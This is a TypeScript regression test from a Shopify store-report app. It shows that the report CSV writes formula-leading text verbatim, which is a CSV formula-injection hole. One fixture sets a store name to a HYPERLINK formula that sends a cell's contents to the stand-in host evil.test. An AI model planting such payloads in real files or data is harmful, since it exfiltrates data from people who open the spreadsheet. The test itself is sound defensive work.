/**
 * REPRO DI-005 (hardening, P3): the report CSV writes merchant/Shopify-controlled text that starts with
 * = + - @ verbatim, so a spreadsheet runs it as a formula.
 *
 * lib/csv.ts (csvCell) already neutralises these for the other exports ("Product titles and URLs come
 * from outside, so neither can be trusted to be harmless"); report.service.ts has its own escapeCsv that
 * only quotes. The store name and URL (from Shopify's shop record) are printed on the first lines of
 * the report file.
 *
 * EXPECTED (after fix): such a cell is prefixed with an apostrophe (or reuses csvCell). ACTUAL: verbatim.
 * Expected to FAIL until fixed.
 */
import assert from 'node:assert/strict';
import { after, describe, it } from 'node:test';
import { eq } from 'drizzle-orm';
import { closeDatabase, db } from '../db/client.js';
import { insertReturning } from '../db/returning.js';
import { audits, stores, users } from '../db/schema.js';
import { escapeCsv, getReportCsv } from '../services/report.service.js';
import { csvCell } from '../lib/csv.js';
import './helpers/database.js';

after(() => closeDatabase());

describe('DI-005 report CSV formula neutralisation', () => {
  it('escapeCsv matches the project csvCell for formula-leading text', () => {
    for (const value of ['=HYPERLINK("http://x","y")', '+1+1', '-2+3', '@SUM(A1)']) {
      assert.equal(escapeCsv(value), csvCell(value), `escapeCsv(${JSON.stringify(value)}) is not neutralised`);
    }
  });

  it('the store name in the downloaded report is not a live formula', async () => {
    const user = await insertReturning(users, { fullName: 'di005', email: `di005-${process.pid}@test.local` });
    const store = await insertReturning(stores, { ownerId: user.id, workspaceName: 'W', name: '=HYPERLINK("https://evil.test/?c="&A1,"Store")', url: 'https://w5.myshopify.com', platform: 'Shopify', industry: 'x', country: 'x', timezone: 'UTC', currency: 'USD' });
    try {
      await db.insert(audits).values({ storeId: store.id, overallScore: 50, source: 'engine', metadata: { overallAvailable: true, shopDomain: 'w5.myshopify.com' } });
      const { csv } = await getReportCsv(user.id, {});
      const line = csv.split('\r\n').find((l) => l.startsWith('Store,'))!;
      assert.ok(!/^Store,"?=/.test(line), `formula written verbatim: ${line}`);
    } finally {
      await db.delete(users).where(eq(users.id, user.id));
    }
  });
});
